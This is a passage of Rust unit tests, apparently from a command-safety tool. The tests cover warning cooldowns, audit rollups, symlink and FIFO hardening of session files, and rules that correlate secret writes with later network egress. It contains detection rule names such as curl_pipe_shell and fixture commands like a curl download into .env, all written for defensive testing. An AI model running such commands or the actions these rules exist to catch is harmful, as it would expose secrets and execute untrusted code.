        assert!(domains.contains(&"github.com".to_string()));
        assert_eq!(domains.len(), 2);
    }

    #[test]
    fn suppress_check_is_session_backed() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let sid = "test-suppress-1";
        // First sighting starts the cooldown and is NOT suppressed.
        assert!(!suppress_check(sid, "curl_pipe_shell", None, 3600));
        // A separate call (a fresh one-shot process behaves the same) reads the
        // persisted cooldown and reports suppressed.
        assert!(suppress_check(sid, "curl_pipe_shell", None, 3600));
        // A different rule is independent.
        assert!(!suppress_check(sid, "other_rule", None, 3600));
        // The cooldown is persisted on the session record.
        let sw = load(sid);
        assert!(sw.cooldowns.contains_key("curl_pipe_shell"));
        global_state.remove_env("XDG_STATE_HOME");
        global_state.remove_env("TIRITH_LOG");
    }

    #[test]
    fn cooldown_expires_exactly_at_the_capped_second() {
        let mut cooldowns = BTreeMap::new();
        let tick = SignedDuration::from_nanos(1);
        let start = Timestamp::UNIX_EPOCH + tick;
        let expiry = start + SignedDuration::from_secs(i64::from(u32::MAX));

        assert!(!check_cooldown(&mut cooldowns, "rule", start, u64::MAX));
        assert_eq!(cooldowns["rule"], "2106-02-07T06:28:15.000000001+00:00");
        assert!(check_cooldown(&mut cooldowns, "rule", expiry - tick, 1));
        assert!(!check_cooldown(&mut cooldowns, "rule", expiry, 1));

        let near_max = Timestamp::MAX - tick;
        assert!(!check_cooldown(&mut cooldowns, "rule", near_max, 1));
        assert_eq!(cooldowns["rule"], utc::rfc3339(Timestamp::MAX));
    }

    #[test]
    fn suppress_check_clamps_overflowing_cooldown() {
        // A `cooldown_secs` above i64::MAX must NOT wrap negative (which would
        // place the expiry in the past and instantly expire the cooldown). After
        // clamping, the first sighting starts a far-future cooldown and the second
        // sighting (same key) is suppressed.
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let sid = "test-suppress-overflow";
        // u64::MAX would overflow i64; the clamp keeps the expiry in the future.
        assert!(!suppress_check(sid, "curl_pipe_shell", None, u64::MAX));
        assert!(
            suppress_check(sid, "curl_pipe_shell", None, u64::MAX),
            "an overflowing cooldown must clamp (not wrap negative) and stay active"
        );
        // The persisted expiry parses as a real, future RFC3339 instant.
        let sw = load(sid);
        let expiry = sw
            .cooldowns
            .get("curl_pipe_shell")
            .expect("cooldown persisted");
        let parsed = utc::parse_rfc3339(expiry).expect("expiry is valid RFC3339");
        assert!(
            parsed > Timestamp::now(),
            "clamped expiry must be in the future, got {expiry}"
        );
        global_state.remove_env("XDG_STATE_HOME");
        global_state.remove_env("TIRITH_LOG");
    }

    /// W6 safety contract: a SUPPRESSED hit must emit a compact
    /// `finding_suppressed` audit rollup (the "never dropped silently"
    /// guarantee). Drives `suppress_check` with logging ENABLED and reads the
    /// audit log back to assert the rollup landed.
    #[cfg(unix)]
    #[test]
    fn suppress_check_emits_finding_suppressed_rollup() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        // Isolate BOTH state (session record) and data (audit log) into the temp
        // dir, and ENABLE logging so the rollup is actually written.
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path().join("state"));
        global_state.set_env("XDG_DATA_HOME", dir.path().join("data"));
        global_state.set_env("TIRITH_LOG", "1");

        let result = std::panic::catch_unwind(|| {
            let sid = "test-suppress-rollup";
            // First sighting starts the cooldown, is NOT suppressed, emits nothing.
            assert!(!suppress_check(sid, "curl_pipe_shell", None, 3600));
            // Second sighting is suppressed -> must emit the rollup.
            assert!(suppress_check(sid, "curl_pipe_shell", None, 3600));

            let log = crate::audit::audit_log_path().expect("audit log path");
            let body = std::fs::read_to_string(&log).expect("audit log written");
            let rollup = body.lines().find(|l| l.contains("finding_suppressed"));
            let rollup = rollup.expect("a finding_suppressed rollup line must exist");
            let v: serde_json::Value =
                serde_json::from_str(rollup).expect("rollup line is valid JSON");
            assert_eq!(v["event"], "finding_suppressed");
            assert_eq!(v["hook_type"], "cooldown");
            assert_eq!(v["integration"], "suppression");
            assert!(
                v["detail"]
                    .as_str()
                    .map(|d| d.contains("rule_id=curl_pipe_shell"))
                    .unwrap_or(false),
                "rollup detail must carry the rule id: {v}"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        global_state.remove_env("XDG_STATE_HOME");
        global_state.remove_env("XDG_DATA_HOME");
        global_state.remove_env("TIRITH_LOG");

        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// H12 crash-atomic write: after a `with_session_locked` mutation the session
    /// file must be FULLY replaced (parses, carries the mutation) via temp+rename,
    /// leaving NO stray temp sibling in the sessions dir; and a SECOND mutation on
    /// the same session must still apply (the dedicated-lock-file + atomic-rename
    /// design keeps concurrent-safe semantics). The old in-place truncate could
    /// leave the file empty after a crash between `set_len(0)` and the write.
    #[cfg(unix)]
    #[test]
    fn with_session_locked_write_is_atomic_and_leaves_no_temp() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "h12-atomic-session";
            // First mutation: starts a cooldown (writes `curl_pipe_shell` -> expiry).
            assert!(!suppress_check(sid, "curl_pipe_shell", None, 3600));

            let path = session_state_path(sid).expect("session path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();

            // The session file is fully written: it parses and carries the mutation.
            let body = std::fs::read_to_string(&path).expect("session file written");
            let parsed: SessionWarnings = serde_json::from_str(&body).expect("session file parses");
            assert!(
                parsed.cooldowns.contains_key("curl_pipe_shell"),
                "the mutation (cooldown) must be present in the persisted session"
            );

            // No leftover temp sibling from the temp+rename remains in the dir: a
            // `NamedTempFile` that was written but never `persist`ed (the crash/error
            // path) would survive as a `.tmpXXXXXX` file. (`.last_gc`, the session
            // JSON, and the `.json.lock` are legitimate persistent entries.)
            let temp_leaks: Vec<_> = std::fs::read_dir(&sessions_dir)
                .expect("read sessions dir")
                .filter_map(|e| e.ok())
                .map(|e| e.file_name().to_string_lossy().into_owned())
                .filter(|n| n.starts_with(".tmp"))
                .collect();
            assert!(
                temp_leaks.is_empty(),
                "no temp sibling must remain after the atomic rename: {temp_leaks:?}"
            );

            // A SECOND mutation in the same session still applies: a second distinct
            // rule starts its own cooldown, and the first cooldown is preserved.
            assert!(!suppress_check(sid, "dotfile_overwrite", None, 3600));
            let body2 = std::fs::read_to_string(&path).expect("session file rewritten");
            let parsed2: SessionWarnings =
                serde_json::from_str(&body2).expect("rewritten session parses");
            assert!(
                parsed2.cooldowns.contains_key("curl_pipe_shell")
                    && parsed2.cooldowns.contains_key("dotfile_overwrite"),
                "the second mutation must apply without dropping the first: {:?}",
                parsed2.cooldowns
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// Security: a SYMLINK planted at the session LOCK path must be refused, so
    /// lock identity cannot be redirected to an attacker-chosen inode (which would
    /// break the serialization guarantee for concurrent writers). The guarded
    /// `with_session_locked` must skip the mutation entirely: it neither writes
    /// through the symlink nor persists the session data file.
    #[cfg(unix)]
    #[test]
    fn with_session_locked_refuses_symlinked_lock() {
        use crate::event_buffer::{EventKind, TypedEvent};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "symlinked-lock-session";
            let path = session_state_path(sid).expect("session path");
            let lock_path = session_lock_path(sid).expect("lock path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();
            std::fs::create_dir_all(&sessions_dir).expect("create sessions dir");

            // A sentinel OUTSIDE the sessions dir; the lock symlink targets it, so a
            // followed open would create/clobber it instead of the real lock inode.
            let outside = dir.path().join("outside-lock-target");
            std::os::unix::fs::symlink(&outside, &lock_path).expect("plant lock symlink");

            // Drive a locked mutation. The symlinked lock must be refused, so the
            // mutation is skipped: no session data file is written.
            record_typed_event(
                sid,
                TypedEvent::new(
                    &utc::rfc3339(Timestamp::now()),
                    EventKind::Network,
                    "network_egress",
                ),
            );

            assert!(
                !path.exists(),
                "a refused symlinked lock must skip the mutation: session file must not be written"
            );
            assert!(
                !outside.exists(),
                "the lock open must not have been followed through the symlink to the sentinel"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// W6: `suppress_check` must prune ALL expired cooldown entries, not only the
    /// key under test, so `cooldowns` cannot grow unbounded across many distinct
    /// rule/target keys in a long-lived session.
    #[cfg(unix)]
    #[test]
    fn suppress_check_prunes_expired_cooldowns_globally() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "prune-cooldowns-session";
            // Seed an EXPIRED cooldown for a DIFFERENT key (far-past expiry).
            with_session_locked(sid, |sw| {
                sw.cooldowns.insert(
                    "old::expired".to_string(),
                    "2000-01-01T00:00:00+00:00".to_string(),
                );
            });
            assert!(load(sid).cooldowns.contains_key("old::expired"));

            // A suppression check for a NEW key must prune the unrelated expired entry.
            suppress_check(sid, "new_rule", None, 3600);
            let after = load(sid).cooldowns;
            assert!(
                !after.contains_key("old::expired"),
                "an expired cooldown for another key must be pruned globally"
            );
            assert!(
                after.keys().any(|k| k.contains("new_rule")),
                "the new key's cooldown is recorded"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// Security: a SYMLINK planted at the session DATA file path must be refused so
    /// the read/write never follows it to a foreign inode. The mutation is skipped:
    /// the symlink target is not written through and the path stays the symlink.
    #[cfg(unix)]
    #[test]
    fn with_session_locked_refuses_symlinked_session_file() {
        use crate::event_buffer::{EventKind, TypedEvent};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "symlinked-session-file";
            let path = session_state_path(sid).expect("session path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();
            std::fs::create_dir_all(&sessions_dir).expect("create sessions dir");

            // A sentinel OUTSIDE the sessions dir; the session symlink targets it, so a
            // followed read/write would touch it instead of the real session inode.
            let outside = dir.path().join("outside-session-target");
            std::fs::write(&outside, "{}").expect("write sentinel");
            std::os::unix::fs::symlink(&outside, &path).expect("plant session symlink");

            record_typed_event(
                sid,
                TypedEvent::new(
                    &utc::rfc3339(Timestamp::now()),
                    EventKind::Network,
                    "network_egress",
                ),
            );

            assert_eq!(
                std::fs::read_to_string(&outside).expect("sentinel readable"),
                "{}",
                "a refused symlinked session file must not be written through to the target"
            );
            assert!(
                std::fs::symlink_metadata(&path)
                    .expect("path meta")
                    .file_type()
                    .is_symlink(),
                "the session path must remain the (refused) symlink, not be replaced"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// Security: `load()` is the PUBLIC read path (`tirith warnings`). A SYMLINK
    /// planted at the session JSON must NOT be followed to a foreign file; the
    /// O_NOFOLLOW open refuses it and `load` returns a fresh (empty) accumulator, so
    /// `tirith warnings` never renders an outside session's contents.
    #[cfg(unix)]
    #[test]
    fn load_refuses_symlinked_session_file() {
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());

        let result = std::panic::catch_unwind(|| {
            let sid = "symlink-read";
            let path = session_state_path(sid).expect("session path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();
            std::fs::create_dir_all(&sessions_dir).expect("create sessions dir");

            // An OUTSIDE session JSON with a recognizable marker; the session path is
            // a symlink to it. A FOLLOWED read would surface total_warnings = 4242.
            let outside = dir.path().join("outside-session.json");
            std::fs::write(
                &outside,
                r#"{"session_id":"foreign","session_start":"2020-01-01T00:00:00+00:00","total_warnings":4242,"events":[]}"#,
            )
            .expect("write outside session");
            std::os::unix::fs::symlink(&outside, &path).expect("plant session symlink");

            let loaded = load(sid);
            assert_eq!(
                loaded.total_warnings, 0,
                "load() must refuse a symlinked session file, not surface the foreign session"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// Security: `load()` must refuse a NON-REGULAR session file (FIFO / device /
    /// socket) and never block. A FIFO at the session path would hang a plain blocking
    /// read; the no-follow + O_NONBLOCK + regular-file helper returns immediately and
    /// `load` yields a fresh accumulator. (This test would HANG if the fix regressed.)
    #[cfg(unix)]
    #[test]
    fn load_refuses_fifo_session_file() {
        use std::os::unix::ffi::OsStrExt;
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());

        let result = std::panic::catch_unwind(|| {
            let sid = "fifo-read";
            let path = session_state_path(sid).expect("session path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();
            std::fs::create_dir_all(&sessions_dir).expect("create sessions dir");

            // Plant a FIFO at the session path; a blocking read would hang here.
            let c = std::ffi::CString::new(path.as_os_str().as_bytes()).expect("cstring");
            assert_eq!(
                unsafe { libc::mkfifo(c.as_ptr(), 0o600) },
                0,
                "mkfifo failed"
            );

            let loaded = load(sid);
            assert_eq!(
                loaded.total_warnings, 0,
                "a FIFO session file must yield a fresh accumulator, not hang or be read"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// Security: `with_session_locked` (the writer path) must likewise refuse a
    /// NON-REGULAR session file, so a planted FIFO cannot block `record_warning` /
    /// `suppress_check`. The mutation is skipped (no hang; the FIFO is not written
    /// through and the path stays a FIFO).
    #[cfg(unix)]
    #[test]
    fn with_session_locked_refuses_fifo_session_file() {
        use crate::event_buffer::{EventKind, TypedEvent};
        use std::os::unix::ffi::OsStrExt;
        use std::os::unix::fs::FileTypeExt;
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "fifo-write";
            let path = session_state_path(sid).expect("session path");
            let sessions_dir = path.parent().expect("sessions dir").to_path_buf();
            std::fs::create_dir_all(&sessions_dir).expect("create sessions dir");

            let c = std::ffi::CString::new(path.as_os_str().as_bytes()).expect("cstring");
            assert_eq!(
                unsafe { libc::mkfifo(c.as_ptr(), 0o600) },
                0,
                "mkfifo failed"
            );

            record_typed_event(
                sid,
                TypedEvent::new(
                    &utc::rfc3339(Timestamp::now()),
                    EventKind::Network,
                    "network_egress",
                ),
            );

            assert!(
                std::fs::symlink_metadata(&path)
                    .expect("path meta")
                    .file_type()
                    .is_fifo(),
                "the session path must remain the (refused) FIFO; the mutation was skipped"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// A session JSON carrying raw invalid UTF-8 inside a string is corrupt to both
    /// reader and writer. The presentation reader may return a fresh in-memory view,
    /// but the writer must preserve the bytes: this file is imported once as legacy
    /// security history by strict execution-state initialization, and silently
    /// replacing it would convert an unknown-history failure into an authorization.
    #[cfg(unix)]
    #[test]
    fn reader_degrades_but_writer_preserves_invalid_utf8_session() {
        use crate::event_buffer::{EventKind, TypedEvent};
        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        let prev_state = std::env::var("XDG_STATE_HOME").ok();
        let prev_log = std::env::var("TIRITH_LOG").ok();
        // GlobalStateGuard restores the exact prior process state.
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let sid = "invalid-utf8";
            let path = session_state_path(sid).expect("session path");
            std::fs::create_dir_all(path.parent().expect("sessions dir")).expect("mkdir");

            // Structurally valid JSON whose session_id string holds a raw 0xFF byte
            // (invalid UTF-8) plus a recognizable total_warnings = 7.
            let mut corrupt = br#"{"session_id":"x"#.to_vec();
            corrupt.push(0xFF);
            corrupt.extend_from_slice(
                br#"","session_start":"2020-01-01T00:00:00+00:00","total_warnings":7,"events":[]}"#,
            );
            std::fs::write(&path, &corrupt).expect("write corrupt session");

            // READER: load() rejects invalid UTF-8 as corrupt -> fresh.
            assert_eq!(
                load(sid).total_warnings,
                0,
                "reader must treat an invalid-UTF-8 session as corrupt, not surface total=7"
            );

            // WRITER: a best-effort mutation refuses to overwrite the corrupt legacy
            // source. This preserves the fail-closed signal for strict initialization
            // instead of erasing unknown security history.
            record_typed_event(
                sid,
                TypedEvent::new(
                    &utc::rfc3339(Timestamp::now()),
                    EventKind::Network,
                    "network_egress",
                ),
            );
            let after = std::fs::read(&path).expect("read preserved session");
            assert_eq!(
                after, corrupt,
                "writer must leave corrupt legacy security history byte-for-byte untouched"
            );
            assert_eq!(
                load(sid).total_warnings,
                0,
                "presentation reads must continue to degrade safely instead of surfacing total=7"
            );
        });

        // GlobalStateGuard restores the exact prior process state.
        {
            match prev_state {
                Some(v) => global_state.set_env("XDG_STATE_HOME", v),
                None => global_state.remove_env("XDG_STATE_HOME"),
            }
            match prev_log {
                Some(v) => global_state.set_env("TIRITH_LOG", v),
                None => global_state.remove_env("TIRITH_LOG"),
            }
        }
        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// W7 atomicity: when `correlate_session` returns a fresh hit, the SAME
    /// session record must ALREADY hold both the de-dup signature AND the
    /// `WarningEvent` — with no second call. The previous design marked the
    /// signature in one write and appended the warning event in a separate
    /// best-effort write, so a crash between them dropped the hit from
    /// `tirith warnings` forever. Folding both into one locked mutation closes it.
    #[cfg(unix)]
    #[test]
    fn correlate_session_persists_marker_and_warning_atomically() {
        use crate::event_buffer::{EventKind, TypedEvent};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let session_id = "w7-atomic-correlation";
            // Seed a SecretWrite THEN a strictly-later Network, both inside the
            // 30s window, so `correlate` yields a SecretWriteThenNetwork hit.
            let base = Timestamp::now();
            let t_secret = utc::rfc3339(base - SignedDuration::from_secs(10));
            let t_net = utc::rfc3339(base - SignedDuration::from_secs(5));
            record_typed_event(
                session_id,
                TypedEvent::new(&t_secret, EventKind::SecretWrite, "secret_file_write"),
            );
            record_typed_event(
                session_id,
                TypedEvent::new(&t_net, EventKind::Network, "network_egress"),
            );

            let policy = crate::policy::Policy::default();
            let hits =
                correlate_session(session_id, "curl https://x.example -o .env", &policy, &[]);
            let hit = hits
                .iter()
                .find(|h| h.rule_id == RuleId::SecretWriteThenNetwork)
                .expect("the seeded sequence must surface a SecretWriteThenNetwork hit");
            let signature = hit.signature.clone();

            // Load the session FRESH (no further correlate call): both the marker
            // and the warning event must already be persisted together.
            let session = load(session_id);
            assert!(
                session
                    .surfaced_correlations
                    .iter()
                    .any(|s| s == &signature),
                "the de-dup signature must be persisted: {:?}",
                session.surfaced_correlations
            );
            assert!(
                session
                    .events
                    .iter()
                    .any(|e| e.rule_id == RuleId::SecretWriteThenNetwork.to_string()),
                "the WarningEvent must be persisted in the SAME record as the marker: {:?}",
                session
                    .events
                    .iter()
                    .map(|e| &e.rule_id)
                    .collect::<Vec<_>>()
            );
            assert_eq!(
                session.total_warnings, 1,
                "the surfaced correlation must bump total_warnings exactly once"
            );

            // And the dedup holds: a second correlate over the same (still in
            // window) ring surfaces nothing and adds no duplicate warning event.
            let again =
                correlate_session(session_id, "curl https://x.example -o .env", &policy, &[]);
            assert!(
                !again
                    .iter()
                    .any(|h| h.rule_id == RuleId::SecretWriteThenNetwork),
                "an already-surfaced correlation must not re-emit"
            );
            let session = load(session_id);
            assert_eq!(
                session
                    .events
                    .iter()
                    .filter(|e| e.rule_id == RuleId::SecretWriteThenNetwork.to_string())
                    .count(),
                1,
                "the warning event must not be duplicated on a re-correlate"
            );
        });

        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }

    /// W7 (E3): a surfaced correlation must stay DEDUPED for as long as its source
    /// events remain in the typed-event window, even after MANY other distinct
    /// correlations are surfaced. The previous design capped `surfaced_correlations`
    /// at an INDEPENDENT 100, smaller than the 200-event window: once >100 fresh
    /// hits were surfaced, the original signature was evicted while its SOURCE events
    /// were still in-window and still correlatable, so the next command re-emitted
    /// and double-counted it. Eviction is now lockstep with the event window, so the
    /// original survives. This drives well past the OLD 100 cap to prove it.
    #[cfg(unix)]
    #[test]
    fn surfaced_correlation_not_re_emitted_while_source_events_live() {
        use crate::event_buffer::{EventKind, TypedEvent};

        let mut global_state = GlobalStateGuard::new().expect("isolate process-global test state");
        let dir = tempfile::tempdir().unwrap();
        global_state.set_env("XDG_STATE_HOME", dir.path());
        global_state.set_env("TIRITH_LOG", "0");

        let result = std::panic::catch_unwind(|| {
            let session_id = "w7-surfaced-retention-e3";
            let policy = crate::policy::Policy::default();
            // Capture a fixed base safely in the future. Correlation deliberately
            // treats a valid future timestamp as live during a local-clock rollback,
            // so this exercises the production rule while remaining deterministic
            // when a contended full-suite run makes 260 fsync-backed mutations take
            // longer than the 20-second mass-deletion window.
            // Keep the synthetic events well ahead of even a heavily contended
            // full-suite run. This fixture performs hundreds of durable writes
            // and can take several minutes under load; a five-minute margin made
            // later events age out for wall-clock reasons unrelated to the
            // de-duplication invariant under test.
            let base = Timestamp::now() + SignedDuration::from_hours(24);
            let stamp =
                |ms_before: i64| utc::rfc3339(base - SignedDuration::from_millis(ms_before));

            // 1) Seed and surface the PROTECTED correlation: SecretWrite then a
            //    strictly-later Network, both in-window.
            record_typed_event(
                session_id,
                TypedEvent::new(&stamp(3000), EventKind::SecretWrite, "secret_file_write"),
            );
            record_typed_event(
                session_id,
                TypedEvent::new(&stamp(2900), EventKind::Network, "network_egress"),
            );
            let first =
                correlate_session(session_id, "curl https://x.example -o .env", &policy, &[]);
            let protected_sig = first
                .iter()
                .find(|h| h.rule_id == RuleId::SecretWriteThenNetwork)
                .expect("the seeded secret->network pair must surface once")
                .signature
                .clone();

            // 2) Surface MANY distinct mass-deletion correlations. Each call adds one
            //    more non-build delete (a NEW latest contributing delete), so each
            //    surfaces a fresh signature keyed on that latest timestamp. Drive
            //    past the OLD independent cap (100) so the protected signature would
            //    have been evicted under the old code.
            const DISTINCT_HITS: usize = 130;
            let mut distinct_seen = 0usize;
            for i in 0..DISTINCT_HITS {
                // Spacing keeps timestamps unique and recent (within ~2s of base).
                let t = stamp(2000 - i as i64 * 10);
                record_typed_event(
                    session_id,
                    TypedEvent::new(&t, EventKind::FileDelete, "file_delete")
                        .with_meta("path", &format!("src/burst{i}.rs")),
                );
                let hits = correlate_session(session_id, "rm src/burst.rs", &policy, &[]);
                if hits.iter().any(|h| h.rule_id == RuleId::MassFileDeletion) {
                    distinct_seen += 1;
                }
            }
            assert!(
                distinct_seen > 100,
                "the burst must surface well over the old 100 cap of distinct hits, got {distinct_seen}"
            );

            // 3) The protected signature must STILL be retained (its source events
            //    are still in the 200-event ring), so re-correlating the same
            //    secret->network pair surfaces NOTHING (still deduped).
            let session = load(session_id);
            assert!(
                session
                    .surfaced_correlations
                    .iter()
                    .any(|s| s == &protected_sig),
                "the protected signature must survive lockstep eviction while its \
                 source events remain in-window"
            );
            let secret_events_live = session
                .typed_events
                .iter()
                .filter(|e| e.kind == EventKind::SecretWrite)
                .count();
            assert_eq!(
                secret_events_live, 1,
                "the seeded SecretWrite must still be live in the typed-event ring"
            );
            let again =
                correlate_session(session_id, "curl https://x.example -o .env", &policy, &[]);
            assert!(
                !again
                    .iter()
                    .any(|h| h.rule_id == RuleId::SecretWriteThenNetwork),
                "the already-surfaced correlation must not re-emit while its source \
                 events are still in-window"
            );
        });

        if let Err(e) = result {
            std::panic::resume_unwind(e);
        }
    }
}

#[cfg(test)]
mod contextual_domain_tests {
    use super::*;
    use crate::extract::{extract_urls, ExtractedUrl};
    use crate::tokenize::ShellType;

    #[test]
    fn contextual_domains_keep_client_identity_and_all_equal_raw_interpretations() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        for raw in [
            "http://0x7f.0x/path",
            "http://user:secret@0x%37f.0x:8080/path?q=1#f",
        ] {
            let evidence = vec![Evidence::Url { raw: raw.into() }];
            assert_eq!(extract_domains_from_evidence(&evidence), ["127.0.0.0"]);
            for shell in [
                ShellType::Posix,
                ShellType::Fish,
                ShellType::PowerShell,
                ShellType::Cmd,
            ] {
                let curl = extract_urls(&format!("curl {raw}"), shell);
                assert_eq!(
                    extract_domains_from_evidence_with_urls(&evidence, &curl),
                    ["0x7f.0x"],
                    "curl {raw} {shell:?}"
                );
                let wget = extract_urls(&format!("wget {raw}"), shell);
                assert_eq!(
                    extract_domains_from_evidence_with_urls(&evidence, &wget),
                    ["127.0.0.0"],
                    "wget {raw} {shell:?}"
                );
                // Equal text is insufficient to choose one client. Repeated
                // findings/URLs must neither discard an identity nor multiply it.
                let mut both = curl.clone();
                both.extend(wget);
                both.extend(curl);
                assert_eq!(
                    extract_domains_from_evidence_with_urls(&evidence, &both),
                    ["0x7f.0x", "127.0.0.0"]
                );
            }
        }
        let raw = "0x7f.0x/path";
        let urls = extract_urls(&format!("curl {raw}"), ShellType::Posix);
        assert_eq!(
            extract_domains_from_evidence_with_urls(&[Evidence::Url { raw: raw.into() }], &urls),
            ["0x7f.0x"]
        );
    }

    #[test]
    fn contextual_warning_recording_retains_dns_identity_and_raw_api_compatibility() {
        let mut state =
            tirith_test_support::GlobalStateGuard::new().expect("isolate warning state");
        let temporary = tempfile::tempdir().expect("temporary warning state");
        state.set_env("XDG_STATE_HOME", temporary.path());
        let raw = "http://0x7f.0x/path";
        let command = format!("curl {raw}; wget {raw}");
        let finding = Finding {
            rule_id: crate::verdict::RuleId::PlainHttpToSink,
            severity: crate::verdict::Severity::Medium,
            title: "contextual warning".into(),
            description: "fixture".into(),
            evidence: vec![Evidence::Url { raw: raw.into() }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        };
        let urls = extract_urls(&command, ShellType::Posix);
        record_outcome_with_urls(
            "contextual-warning-fixture",
            &[&finding],
            &[],
